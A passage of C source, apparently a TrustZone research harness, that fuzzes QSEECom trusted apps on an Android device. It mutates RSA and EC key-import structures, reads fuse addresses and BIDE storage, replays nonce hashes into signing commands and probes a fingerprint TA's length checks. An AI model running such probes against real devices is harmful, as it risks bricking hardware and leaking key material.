            snprintf(ln, sizeof(ln), "== sz10c koff=%#x size=%#x clen=%#x status=%#x\n",
                     koff, ksize, clen, g_fuzz_status);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 25: EC vendor-struct field mutations (offsets/lengths), excluding
       the known cid0/L32 hang. */
    {
        static const struct { uint32_t cid, L, o1, l1, o2, l2, o3, l3; } ev[] = {
            {1, 32, 0x1c, 0, 0x3c, 32, 0x5c, 32},
            {1, 32, 0x1c, 0xffff, 0x3c, 32, 0x5c, 32},
            {1, 32, 0, 32, 0x3c, 32, 0x5c, 32},
            {1, 32, 0x7c, 32, 0x9c, 32, 0xbc, 32},
            {1, 32, 0x1c, 0x1000, 0x3c, 32, 0x5c, 32},
            {1, 32, 0x3c, 32, 0x1c, 32, 0x5c, 32},
            {3, 48, 0x1c, 0, 0x4c, 48, 0x7c, 48},
            {2, 66, 0x1c, 0xffff, 0x5e, 66, 0xa0, 66},
            {4, 32, 0x1c, 32, 0x3c, 32, 0x5c, 32},
            {5, 32, 0x1c, 32, 0x3c, 32, 0x5c, 32},
        };
        for (size_t ei = 0; ei < sizeof(ev) / sizeof(ev[0]) && !*aborted && !live; ei++) {
            uint32_t L = ev[ei].L;
            uint32_t dlen = 0x1c + 3 * L;
            uint32_t Lp = (0x18 + dlen + 3) & ~3u;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x10b); put32(sb, 4, 1); put32(sb, 8, Lp);
            put32(sb, 0xc, 4); put32(sb, 0x10, 0x18); put32(sb, 0x14, dlen);
            put32(sb, 0x18, ev[ei].cid);
            put32(sb, 0x1c, ev[ei].o1); put32(sb, 0x20, ev[ei].l1);
            put32(sb, 0x24, ev[ei].o2); put32(sb, 0x28, ev[ei].l2);
            put32(sb, 0x2c, ev[ei].o3); put32(sb, 0x30, ev[ei].l3);
            for (uint32_t i3 = 0; i3 < 3 * L && 0x34 + i3 < sizeof(sb); i3++)
                sb[0x34 + i3] = (uint8_t)(0x50 + (i3 & 0xf));
            {
                uint32_t q = Lp;
                put32(sb, q, 0x20000001); put32(sb, q + 4, 2); put32(sb, q + 8, 0); q += 12;
                put32(sb, q, 0x20000001); put32(sb, q + 4, 3); put32(sb, q + 8, 0); q += 12;
                put32(sb, q, 0x10000002); put32(sb, q + 4, 3); put32(sb, q + 8, 0); q += 12;
                put32(sb, q, 0x30000003); put32(sb, q + 4, L * 8); put32(sb, q + 8, 0); q += 12;
                if (fuzz_send(h, o, sends, fails, 0x10b, 7400 + (int)ei, 740 + (int)ei,
                              sb, q) == -2) { *aborted = 1; break; }
            }
            snprintf(ln, sizeof(ln), "== chain2 ecf cid=%u L=%u o=%#x/%#x/%#x l=%#x/%#x/%#x status=%#x\n",
                     ev[ei].cid, L, ev[ei].o1, ev[ei].o2, ev[ei].o3,
                     ev[ei].l1, ev[ei].l2, ev[ei].l3, g_fuzz_status);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 22: probe the non-fuse-gated 0x2xx commands (0x204/0x205/0x207)
       with structured payloads; hexdump the response head (key material?). */
    {
        static const uint32_t cmds[] = {0x204, 0x205, 0x207};
        static const uint32_t lens[] = {0x10, 0x20, 0x40, 0x100};
        for (size_t ci = 0; ci < 3 && !*aborted && !live; ci++) {
            for (size_t li = 0; li < 4 && !*aborted && !live; li++) {
                memset(sb, 0, sizeof(sb));
                put32(sb, 0, cmds[ci]);
                put32(sb, 4, 0x18);
                put32(sb, 8, 0x40);
                if (fuzz_send(h, o, sends, fails, cmds[ci], 6600 + vn, 660 + vn,
                              sb, lens[li]) == -2) { *aborted = 1; break; }
                snprintf(ln, sizeof(ln), "== chain2 x2 %#x len=%#x status=%#x\n",
                         cmds[ci], lens[li], g_fuzz_status);
                fprintf(o, "%s", ln); net_line(ln);
                for (int r = 0; r < 0x40; r += 16) {
                    int p = snprintf(ln, sizeof(ln), "== x2rsp %02x:", r);
                    for (int i2 = 0; i2 < 16 && p < (int)sizeof(ln) - 4; i2++)
                        p += snprintf(ln + p, sizeof(ln) - p, " %02x", g_fuzz_rb[r + i2]);
                    snprintf(ln + p, sizeof(ln) - p, "\n");
                    fprintf(o, "%s", ln); net_line(ln);
                }
                fflush(o); fsync(2);
                if (g_fuzz_status != 0) live = 0;
                vn++;
            }
        }
    }
    /* pass 23: EC W=1 vendor-struct field sweep (ordered to explore variants
       before the known cid0/L32 hang). Sends are streamed before the ioctl. */
    {
        static const struct { uint32_t cid, L; } ecv[] = {
            {1, 32}, {2, 32}, {3, 32}, {0, 48}, {0, 66},
            {1, 48}, {2, 66}, {3, 48}, {1, 66}, {3, 66},
        };
        for (size_t ei = 0; ei < sizeof(ecv) / sizeof(ecv[0]) && !*aborted && !live; ei++) {
            uint8_t mat2[0x300];
            uint32_t dlen = build_ec(mat2, ecv[ei].cid, ecv[ei].L);
            uint32_t Lp = (0x18 + dlen + 3) & ~3u;
            uint32_t q = Lp;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x10b); put32(sb, 4, 1); put32(sb, 8, Lp);
            put32(sb, 0xc, 4); put32(sb, 0x10, 0x18); put32(sb, 0x14, dlen);
            memcpy(sb + 0x18, mat2, dlen);
            put32(sb, q, 0x20000001); put32(sb, q + 4, 2); put32(sb, q + 8, 0); q += 12;
            put32(sb, q, 0x20000001); put32(sb, q + 4, 3); put32(sb, q + 8, 0); q += 12;
            put32(sb, q, 0x10000002); put32(sb, q + 4, 3); put32(sb, q + 8, 0); q += 12;
            put32(sb, q, 0x30000003); put32(sb, q + 4, ecv[ei].L * 8); put32(sb, q + 8, 0); q += 12;
            if (fuzz_send(h, o, sends, fails, 0x10b, 7300 + (int)ei, 730 + (int)ei,
                          sb, q) == -2) { *aborted = 1; break; }
            snprintf(ln, sizeof(ln), "== chain2 ecv cid=%u L=%u status=%#x\n",
                     ecv[ei].cid, ecv[ei].L, g_fuzz_status);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    if (!live || *aborted) return;
    for (int dl = 0; dl < 3 && !*aborted; dl++) {
        uint32_t data_len = (dl == 0) ? 0 : (dl == 1) ? 0x10 : 0x40;
        memset(sb, 0, sizeof(sb));
        put32(sb, 0, 0x111);
        memcpy(sb + 4, &live, 8);
        put32(sb, 0xc, 0x20); put32(sb, 0x10, 0x10);
        put32(sb, 0x14, 0); put32(sb, 0x18, 0);
        for (uint32_t i = 0; i < data_len && 0x1c + i < sizeof(sb); i++)
            sb[0x1c + i] = (uint8_t)(0x42 + (i & 0xf));
        if (fuzz_send(h, o, sends, fails, 0x111, 6200 + dl, 620 + dl,
                      sb, 0x1c + data_len) == -2) { *aborted = 1; break; }
    }
    if (!*aborted) {
        memset(sb, 0, sizeof(sb));
        put32(sb, 0, 0x112);
        memcpy(sb + 4, &live, 8);
        put32(sb, 0xc, 0x20); put32(sb, 0x10, 0x10);
        put32(sb, 0x14, 0); put32(sb, 0x18, 0);
        if (fuzz_send(h, o, sends, fails, 0x112, 6300, 630, sb, 0x1c) == -2)
            *aborted = 1;
    }
    if (!*aborted) {
        memset(sb, 0, sizeof(sb));
        put32(sb, 0, 0x113);
        memcpy(sb + 4, &live, 8);
        if (fuzz_send(h, o, sends, fails, 0x113, 6400, 640, sb, 0xc) == -2)
            *aborted = 1;
    }
}

/* Structure-aware RSA PKCS#8 import mutations (0x10b W=1). The DER parsers
 * are the deepest remaining reachable surface; SEND lines are streamed before
 * each ioctl so a hang keeps the evidence. */
static void import_fuzz(struct QSEECom_handle *h, FILE *o, int *sends, int *fails)
{
    uint8_t mat[0x800], sb[0x1000];
    uint32_t dlen = build_rsa(mat, 1, 0x80);
    if (dlen < 0x40 || dlen > 0x700) return;
    uint32_t L = (0x18 + dlen + 3) & ~3u;
    for (int v = 0; v < 30; v++) {
        uint8_t m[0x800];
        memcpy(m, mat, dlen);
        uint32_t n = dlen;
        int params = 1;
        if (v == 0) { /* baseline */ }
        else if (v == 1) m[3] = (uint8_t)(m[3] + 0x10);
        else if (v == 2) m[2] ^= 0x01;
        else if (v == 3) m[24] = (uint8_t)(m[24] + 0x10);
        else if (v == 4) m[23] ^= 0x01;
        else if (v == 5) m[6] = 0x01;
        else if (v == 6) m[6] = 0x05;
        else if (v == 7) n = dlen - 0x10;
        else if (v == 8) n = dlen - 0x40;
        else if (v == 9) n = dlen / 2;
        else if (v == 10) { memset(m + dlen, 0xAA, 16); n = dlen + 16; }
        else if (v == 11) m[12] ^= 0xFF;
        else if (v == 12) m[26] ^= 0xFF;
        else if (v == 13) m[dlen - 1] ^= 0xFF;
        else if (v == 14) m[0] = 0x31;
        else if (v == 15) { m[7] = 0x02; m[8] = 0x82; m[9] = 0x10; m[10] = 0x00; }
        else if (v == 16) { n = 0x40; }
        else if (v == 17) { m[22] = 0x03; }
        uint32_t koff = 0x18, mv = n;
        if (v == 18) { m[28] = 0xFF; m[29] = 0xFF; }
        else if (v == 19) { m[35] = 0xFF; m[36] = 0xFF; }
        else if (v == 20) { m[23] = 0xFF; m[24] = 0xFF; }
        else if (v == 21) { m[2] = 0xFF; m[3] = 0xFF; }
        else if (v == 22) { mv = n + 0x20; }
        else if (v == 23) { mv = 0x8; }
        else if (v == 24) { koff = 0x1c; }
        else if (v == 25) { memset(m + n, 0, 0x200); n += 0x200; mv = n; }
        else if (v == 26) { m[1] = 0x9f; }
        else if (v == 27) { m[4] = 0x02; m[5] = 0x82; m[6] = 0x00; }
        else if (v == 28) { m[30] = 0x02; m[31] = 0x82; m[32] = 0xFF; }
        else if (v == 29) { m[33] = 0x02; m[34] = 0x83; m[35] = 0x00; }
        if (n < 0x20 || n > sizeof(m) || n > 0x700) continue;
        if (koff + mv > 0x700) continue;
        uint32_t Lv = (koff + n + 3) & ~3u;
        memset(sb, 0, sizeof(sb));
        put32(sb, 0, 0x10b); put32(sb, 4, 1); put32(sb, 8, Lv);
        put32(sb, 0xc, 4); put32(sb, 0x10, koff); put32(sb, 0x14, mv);
        memcpy(sb + koff, m, n);
        L = Lv;
        if (params) {
            uint32_t q = L;
            put32(sb, q, 0x20000001); put32(sb, q + 4, 2); put32(sb, q + 8, 0); q += 12;
            put32(sb, q, 0x20000001); put32(sb, q + 4, 3); put32(sb, q + 8, 0); q += 12;
            put32(sb, q, 0x10000002); put32(sb, q + 4, 1); put32(sb, q + 8, 0); q += 12;
            put32(sb, q, 0x30000003); put32(sb, q + 4, 0x400); put32(sb, q + 8, 0); q += 12;
            if (fuzz_send(h, o, sends, fails, 0x10b, 7000 + v, 700 + v, sb, q) == -2) break;
        }
    }
}

/* Safe, read-only fingerprint-TA probes (FPC router group/cmd ABI, public
 * reverse-engineered headers). Loaded in a separate QSEECom session; each
 * command is streamed before the ioctl so a hang keeps evidence. */
static void fpc_probe(FILE *o)
{
    static const char *names[] = {"fpctzapp", "fpctzappfingerprint"};
    char ln[192];
    for (int n = 0; n < 2; n++) {
        struct QSEECom_handle *h2 = NULL;
        int sr = QSEECom_start_app(&h2, "/firmware/image", names[n], 0x80);
        snprintf(ln, sizeof(ln), "== fpc load %s rc=%d\n", names[n], sr);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (sr != 0 || !h2) continue;
        {
            uint8_t *base = *(uint8_t **)h2;                 /* handle->shared buf */
            uint32_t blen = *(uint32_t *)((char *)h2 + 8);   /* handle->buf len */
            snprintf(ln, sizeof(ln), "== fpc buf=%p len=%u\n", (void *)base, blen);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (!base || blen < 128) { QSEECom_shutdown_app(&h2); continue; }
            static const uint32_t seq[8][2] = {
                {0x25, 0}, {0x00, 0}, {0x19, 0}, {0x0C, 0},
                {0x14, 0}, {0x11, 0}, {0x2C, 0}, {0x1F, 0}
            };
            for (int i = 0; i < 8; i++) {
                int rc;
                memset(base, 0, 128);
                /* HAL wire order: buffer[0]=cmd->field8 (length/param),
                   buffer[4]=cmd->field0 (cmd_id). */
                ((uint32_t *)base)[0] = seq[i][1];
                ((uint32_t *)base)[1] = seq[i][0];
                snprintf(ln, sizeof(ln), "SEND fpc cmd=%#x p=%#x\n", seq[i][0], seq[i][1]);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
                rc = QSEECom_send_cmd(h2, base, 64, base + 64, 64);
                snprintf(ln, sizeof(ln), "RESP fpc cmd=%#x rc=%d r40=%08x %08x %08x %08x r00=%08x %08x\n",
                         seq[i][0], rc, ((uint32_t *)(base + 64))[0],
                         ((uint32_t *)(base + 64))[1], ((uint32_t *)(base + 64))[2],
                         ((uint32_t *)(base + 64))[3], ((uint32_t *)base)[0],
                         ((uint32_t *)base)[1]);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
                if (rc != 0) break;
            }
        }
        QSEECom_shutdown_app(&h2);
        break;
    }
}

/* Gated blackber probe. Protocol from the kernel source
 * (drivers/bide/tzbb_protocol_public.h): QSEECom app "blackber", 4096-byte
 * shared buffer, request structs {u32 cmd; ...}; cmds 2000..2005 BIDE,
 * 1131 storage-read, 1132 update-sensor. This probe (a) performs the
 * read-only BIDE storage read (1131) with its exact 4-byte request and
 * 0x204-byte response, and (b) sends 4-byte requests for a bounded id list
 * so the TA's length validation answers without any state change.
 * Deliberately skipped: 2003 (generate-nonce; would reset the kernel
 * driver's session nonce) and 1132 (update-sensor; a valid 16-byte struct
 * would write the BIDE database). Activated by /data/local/tmp/hbb_on;
 * the TA is never shut down (the kernel/BIDE owns it). */
static void blackber_sweep(FILE *o)
{
    static const char *apps[] = { "blackber", "blackberry" };
    static const struct { uint32_t lo, hi, skip; } ranges[] = {
        {0x0, 0x20, 0xffffffff}, {0x460, 0x470, 0x46c},
        {0x7d0, 0x7d8, 0x7d3}, {0x1000, 0x1008, 0xffffffff},
    };
    char ln[256];
    struct QSEECom_handle *h = NULL;
    int sr = -1;
    for (size_t a = 0; a < sizeof(apps) / sizeof(apps[0]); a++) {
        sr = QSEECom_start_app(&h, g_path, apps[a], 4096);
        snprintf(ln, sizeof(ln), "== bb app=%s start rc=%d h=%p errno=%d\n",
                 apps[a], sr, (void *)h, errno);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (sr == 0 && h) break;
        h = NULL;
    }
    if (!h) return;
    uint8_t sb[64], rb[1024];
    /* 1131 BIDE storage read: {u32 cmd}, out {status; kbide[64]; jbide[64]}. */
    memset(sb, 0, sizeof(sb));
    memset(rb, 0, sizeof(rb));
    put32(sb, 0, 1131);
    errno = 0; send_alarmed = 0; alarm(8);
    int rc = QSEECom_send_cmd(h, sb, 4, rb, 0x208);
    alarm(0);
    snprintf(ln, sizeof(ln), "== bbrd 1131 rc=%d%s st=%08x\n",
             rc, send_alarmed ? " ALARM" : "", ((uint32_t *)rb)[0]);
    fprintf(o, "%s", ln); net_line(ln);
    for (int r2 = 0; r2 < 0x204; r2 += 16) {
        int p = snprintf(ln, sizeof(ln), "== bbrd %03x:", r2);
        for (int j = 0; j < 16 && p < (int)sizeof(ln) - 4; j++)
            p += snprintf(ln + p, sizeof(ln) - p, " %02x", rb[r2 + j]);
        snprintf(ln + p, sizeof(ln) - p, "\n");
        fprintf(o, "%s", ln); net_line(ln);
    }
    fflush(o); fsync(2);
    /* fuse_read (0x438) trust-anchor probe, GATED by /hfuse_on.
       TA decodes: request {cmd, raw QFPROM address, 1} (12 B), response
       {top status, 0, value64 @+8/+0xc, service status @+0x10}. Small
       "ids" are NOT indices - they are invalid addresses (service status
       2). Valid/known addresses below include the TA's own read at
       0x000A4128 and its 10-entry policy table. Read-only by construction.
       NEVER send 0x439 (fuse_write, 16-B {cmd,addr,value64}; burns fuse). */
    if (access("/data/local/tmp/hfuse_on", F_OK) == 0) {
        static const uint32_t addrs[] = {
            0x000A4128, 0x000A4130, 0x000A4150, 0x000A4158,
            0x000A41D0, 0x000A41E0, 0x000A41E8, 0x000A41F0,
            0x000A41F8, 0x000A4200, 0x000A4410,
            0x000A0140,
            /* CORR control: returns 3, matching RAW 0xA0140. Row 9
               (0xA0148/0xA4148) HANGS the TEE RPC in BOTH banks (verified
               2026-11-27, two windows) - never read it. 0xA607C untested. */
            0x000A4140,
        };
        for (size_t ai = 0; ai < sizeof(addrs) / sizeof(addrs[0]); ai++) {
            memset(sb, 0, sizeof(sb));
            memset(rb, 0, sizeof(rb));
            put32(sb, 0, 0x438);
            put32(sb, 4, addrs[ai]);
            put32(sb, 8, 1);
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_cmd(h, sb, 0xc, rb, 0x40);
            alarm(0);
            uint32_t *w = (uint32_t *)rb;
            snprintf(ln, sizeof(ln),
                     "== bbfr addr=%#010x rc=%d%s top=%08x val=%08x%08x svc=%08x\n",
                     addrs[ai], rc, send_alarmed ? " ALARM" : "",
                     w[0], w[3], w[2], w[4]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
    }
    /* Size-check sweep: 4-byte requests only (all BIDE structs are larger). */
    for (size_t r = 0; r < sizeof(ranges) / sizeof(ranges[0]); r++) {
        for (uint32_t cmd = ranges[r].lo; cmd <= ranges[r].hi; cmd++) {
            if (cmd == ranges[r].skip) continue;
            memset(sb, 0, sizeof(sb));
            memset(rb, 0, sizeof(rb));
            put32(sb, 0, cmd);
            errno = 0; send_alarmed = 0; alarm(8);
            rc = QSEECom_send_cmd(h, sb, 4, rb, 0x100);
            alarm(0);
            uint32_t *w = (uint32_t *)rb;
            snprintf(ln, sizeof(ln), "== bbs %#06x rc=%d%s st=%08x w=%08x %08x %08x\n",
                     cmd, rc, send_alarmed ? " ALARM" : "", w[0], w[1], w[2], w[3]);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
        }
    }
    /* Stage 2 (needs /data/local/tmp/hbide_on): obtain a BIDE session nonce
       (2003), reproduce nonce_hash = SHA-512({session[64], counter u64 LE}),
       and replay it in SIGN_DATA (2002) and VALIDATE_KEYPAIR (2005) with
       zeroed material. Validates the nonce gate that guards the whole BIDE
       parser surface. This desynchronises the kernel driver's nonce until
       the next reboot, hence the separate marker. */
    if (access("/data/local/tmp/hbide_on", F_OK) == 0) {
        uint8_t nonce[64], nh[64], msg[72];
        uint8_t in[0x200], rb2[0x800];
        memset(sb, 0, sizeof(sb)); put32(sb, 0, 2003);
        memset(rb, 0, sizeof(rb));
        errno = 0; send_alarmed = 0; alarm(8);
        rc = QSEECom_send_cmd(h, sb, 4, rb, 68);
        alarm(0);
        uint32_t st = ((uint32_t *)rb)[0];
        memcpy(nonce, rb + 4, 64);
        snprintf(ln, sizeof(ln), "== bbn 2003 rc=%d%s st=%08x n0=%08x %08x\n",
                 rc, send_alarmed ? " ALARM" : "", st,
                 ((uint32_t *)(rb + 4))[0], ((uint32_t *)(rb + 4))[1]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (rc == 0 && st == 0) {
            memcpy(msg, nonce, 64);
            memset(msg + 64, 0, 8); /* counter = 0, LE */
            void *lc = dlopen("libcrypto.so", RTLD_NOW);
            int (*sh512)(const unsigned char *, size_t, unsigned char *) =
                lc ? (int (*)(const unsigned char *, size_t, unsigned char *))
                         dlsym(lc, "SHA512") : NULL;
            snprintf(ln, sizeof(ln), "== bbn sha512=%p\n", (void *)sh512);
            fprintf(o, "%s", ln); net_line(ln);
            if (sh512 && sh512(msg, 72, nh) != 0) sh512 = NULL;
            if (sh512) {
                /* 2002 SIGN_DATA: {cmd, nonce_hash[64], priv_store[116],
                   report_hash[45]} = 229 bytes. */
                memset(in, 0, sizeof(in));
                put32(in, 0, 2002);
                memcpy(in + 4, nh, 64);
                memset(rb2, 0, sizeof(rb2));
                errno = 0; send_alarmed = 0; alarm(8);
                rc = QSEECom_send_cmd(h, in, 229, rb2, 1124);
                alarm(0);
                snprintf(ln, sizeof(ln), "== bbsd 2002 rc=%d%s st=%08x\n",
                         rc, send_alarmed ? " ALARM" : "",
                         ((uint32_t *)rb2)[0]);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
                /* 2005 VALIDATE_KEYPAIR: {cmd, nonce_hash[64], pub[65],
                   pad[3], priv_store[116]} = 252 bytes. */
                memset(in, 0, sizeof(in));
                put32(in, 0, 2005);
                memcpy(in + 4, nh, 64);
                memset(rb2, 0, sizeof(rb2));
                errno = 0; send_alarmed = 0; alarm(8);
                rc = QSEECom_send_cmd(h, in, 252, rb2, 4);
                alarm(0);
                snprintf(ln, sizeof(ln), "== bbvk 2005 rc=%d%s st=%08x\n",
                         rc, send_alarmed ? " ALARM" : "",
                         ((uint32_t *)rb2)[0]);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            }
            if (lc) dlclose(lc);
        }
    }
}

/* Real fpctzapp transport, from the HAL disassembly (fpc_tac_transfer /
 * fpc_tac_alloc_shared in fingerprint.default.so):
 *   sbuf = {u32 ion_size, u32 ion_base_lo}; the kernel's modified-cmd path
 *   replaces sbuf[4] with the ION buffer's physical address (ifd offset 4),
 *   and the TA reads/writes the ION buffer through it. rsp = sbuf+0x40, 0x40.
 *   ION packet: +0 cmd|param (u64), +8 status, +0xc count/id, +0x10 data.
 * The old fpc_probe used plain QSEECom_send_cmd, which never patched the
 * pointer - that is why the TA stayed silent. Gated by /hfpc_on. */
#define ION_IOC_ALLOC_ 0xC0204900UL
#define ION_IOC_MAP_   0xC0084902UL
struct ion_alloc_q { uint64_t len, align; uint32_t heap_mask, flags, handle; };
struct ion_fd_q { int32_t handle, fd; };
struct qsee_ion_fd { int32_t fd; uint32_t off; };
extern int QSEECom_send_modified_cmd(struct QSEECom_handle *h, void *sb, uint32_t sl,
                                     void *rb, uint32_t rl, struct qsee_ion_fd *ifd);

/* One real fpctzapp exchange: packet {w0 | w1<<32} in the ION buffer, the
 * 0x40-byte header in the QSEECom handle's shared buffer. */
static int fpc_send1(struct QSEECom_handle *h, uint8_t *base, uint8_t *ion,
                     int ionfd, uint32_t w0, uint32_t w1, uint32_t w2)
{
    memset(ion, 0, 0x1000);
    put32(ion, 0, w0);
    put32(ion, 4, w1);
    put32(ion, 0xc, w2);
    memset(base, 0, 0x80);
    put32(base, 0, 0x1000);
    struct qsee_ion_fd ifd[4];
    memset(ifd, 0, sizeof(ifd));
    ifd[0].fd = ionfd; ifd[0].off = 4;
    errno = 0; send_alarmed = 0; alarm(8);
    int rc = QSEECom_send_modified_cmd(h, base, 0x40, base + 0x40, 0x40, ifd);
    alarm(0);
    return rc;
}

static void fpc_real_probe(FILE *o)
{
    char ln[256];
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) {
        snprintf(ln, sizeof(ln), "== freal ion open errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x1000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) {
        snprintf(ln, sizeof(ln), "== freal ion alloc errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) {
        snprintf(ln, sizeof(ln), "== freal ion map errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    uint8_t *buf = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) {
        snprintf(ln, sizeof(ln), "== freal ion mmap errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(fdq.fd); close(ion); return;
    }
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
    snprintf(ln, sizeof(ln), "== freal start rc=%d h=%p errno=%d ionfd=%d\n",
             sr, (void *)h, errno, fdq.fd);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) goto out;
    {
        /* The modfd path translates user pointers inside the handle's shared
         * buffer (__qseecom_uvirt_to_kvirt), so cmd/rsp must live there. */
        uint8_t *base = *(uint8_t **)h;
        uint32_t blen = *(uint32_t *)((char *)h + 8);
        snprintf(ln, sizeof(ln), "== freal buf=%p len=%u\n", (void *)base, blen);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (!base || blen < 0x80) goto out;
        /* {word0, word1} as stored in ION[0]/ION[4]. Values decoded from the
         * HAL's fpc_tee_* packet stores (the u64 is {word0 | word1<<32}).
         * Identify is last: it may start a capture and block on the sensor. */
        /* SAFE allowlist only (dispatcher map 2026-12-03): no
           begin_enrol/identify/delete/load_empty_db/set_active. */
        static const uint32_t pr[][2] = {
            {0xb, 11}, /* get_template_db_id (safe) */
            {0xb, 8},  /* get_template_ids (safe with empty DB) */
            {0xb, 6},  /* unknown sub -> safe negative oracle (-1) */
            {6, 3},    /* get_sensor_info */
            {9, 4},    /* kpi build info */
            {0xc, 0},  /* common no-op */
            {3, 2},    /* get_enrol_challenge (read-only) */
            {3, 4},    /* get_auth_result (read-only) */
        };
        for (size_t i = 0; i < sizeof(pr) / sizeof(pr[0]); i++) {
            memset(buf, 0, 0x1000);
            put32(buf, 0, pr[i][0]);
            put32(buf, 4, pr[i][1]);
            memset(base, 0, 0x80);
            put32(base, 0, 0x1000); /* ion size; +4 is patched to phys */
            struct qsee_ion_fd ifd[4];
            memset(ifd, 0, sizeof(ifd));
            ifd[0].fd = fdq.fd; ifd[0].off = 4;
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_modified_cmd(h, base, 0x40, base + 0x40, 0x40, ifd);
            alarm(0);
            uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
            snprintf(ln, sizeof(ln), "== freal cmd=%u p=%u rc=%d%s st=%08x ion=%08x %08x %08x %08x rsp=%08x %08x\n",
                     pr[i][0], pr[i][1], rc, send_alarmed ? " ALARM" : "",
                     iw[2], iw[0], iw[1], iw[2], iw[3], rw[0], rw[1]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            for (int r = 0x10; r < 0x40; r += 16) {
                int p = snprintf(ln, sizeof(ln), "== fion %02x:", r);
                for (int j = 0; j < 16 && p < (int)sizeof(ln) - 4; j++)
                    p += snprintf(ln + p, sizeof(ln) - p, " %02x", buf[r + j]);
                snprintf(ln + p, sizeof(ln) - p, "\n");
                fprintf(o, "%s", ln); net_line(ln);
            }
        }
        /* Build info: packet (9,4), ION+0xc = max length 0x400; the TA
           writes the build string at ION+0x10. */
        {
            int rc = fpc_send1(h, base, buf, fdq.fd, 9, 4, 0x400);
            uint32_t *iw = (uint32_t *)buf;
            snprintf(ln, sizeof(ln), "== fbuild rc=%d st=%08x\n", rc, iw[2]);
            fprintf(o, "%s", ln); net_line(ln);
            for (int r = 0x10; r < 0x90; r += 32) {
                int p = snprintf(ln, sizeof(ln), "== fbld %02x:", r);
                for (int j = 0; j < 32 && p < (int)sizeof(ln) - 40; j++)
                    p += snprintf(ln + p, sizeof(ln) - p, " %02x", buf[r + j]);
                p += snprintf(ln + p, sizeof(ln) - p, " |");
                for (int j = 0; j < 32 && p < (int)sizeof(ln) - 2; j++) {
                    unsigned char c = buf[r + j];
                    ln[p++] = (c >= 32 && c < 127) ? (char)c : '.';
                }
                ln[p] = 0;
                snprintf(ln + p, sizeof(ln) - p, "\n");
                fprintf(o, "%s", ln); net_line(ln);
            }
            fflush(o); fsync(2);
        }
        /* Enrol challenge twice: randomness check; u64 at ION+8, status +0x10. */
        for (int t = 0; t < 2; t++) {
            int rc = fpc_send1(h, base, buf, fdq.fd, 3, 2, 0);
            uint32_t *iw = (uint32_t *)buf;
            snprintf(ln, sizeof(ln), "== fchal%d rc=%d st=%08x ch=%08x%08x stat10=%08x\n",
                     t, rc, iw[2], iw[3], iw[2], iw[4]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
        /* Count-bound probes: get_finger_ids with counts above the HAL's
           cap of 5; the TA must clamp against the declared ION size 0x1000
           (0x10 header + 4*count). */
        {
            int fz = (access("/data/local/tmp/hfpc_fuzz", F_OK) == 0);
            static const uint32_t cnts[] = { 1, 5, 6, 0x40, 0x100, 0x3fc, 0x400 };
            static const uint32_t big[] = { 0x1000, 0x10000000, 0xffffffffu };
            for (size_t ci = 0; ci < sizeof(cnts) / sizeof(cnts[0]); ci++) {
                int rc = fpc_send1(h, base, buf, fdq.fd, 0xb, 8, cnts[ci]);
                uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
                snprintf(ln, sizeof(ln), "== fcnt n=%u rc=%d st=%08x rsp=%08x\n",
                         cnts[ci], rc, iw[2], rw[0]);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            }
            if (fz) for (size_t ci = 0; ci < sizeof(big) / sizeof(big[0]); ci++) {
                int rc = fpc_send1(h, base, buf, fdq.fd, 0xb, 8, big[ci]);
                uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
                snprintf(ln, sizeof(ln), "== fcntB n=%u rc=%d st=%08x rsp=%08x\n",
                         big[ci], rc, iw[2], rw[0]);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            }
            /* Declared-length trust test (gated): the TA uses sbuf[0] as
               the packet size and does not cross-check the real ION
               allocation. Safe handlers only; one value at a time. */
            if (fz) {
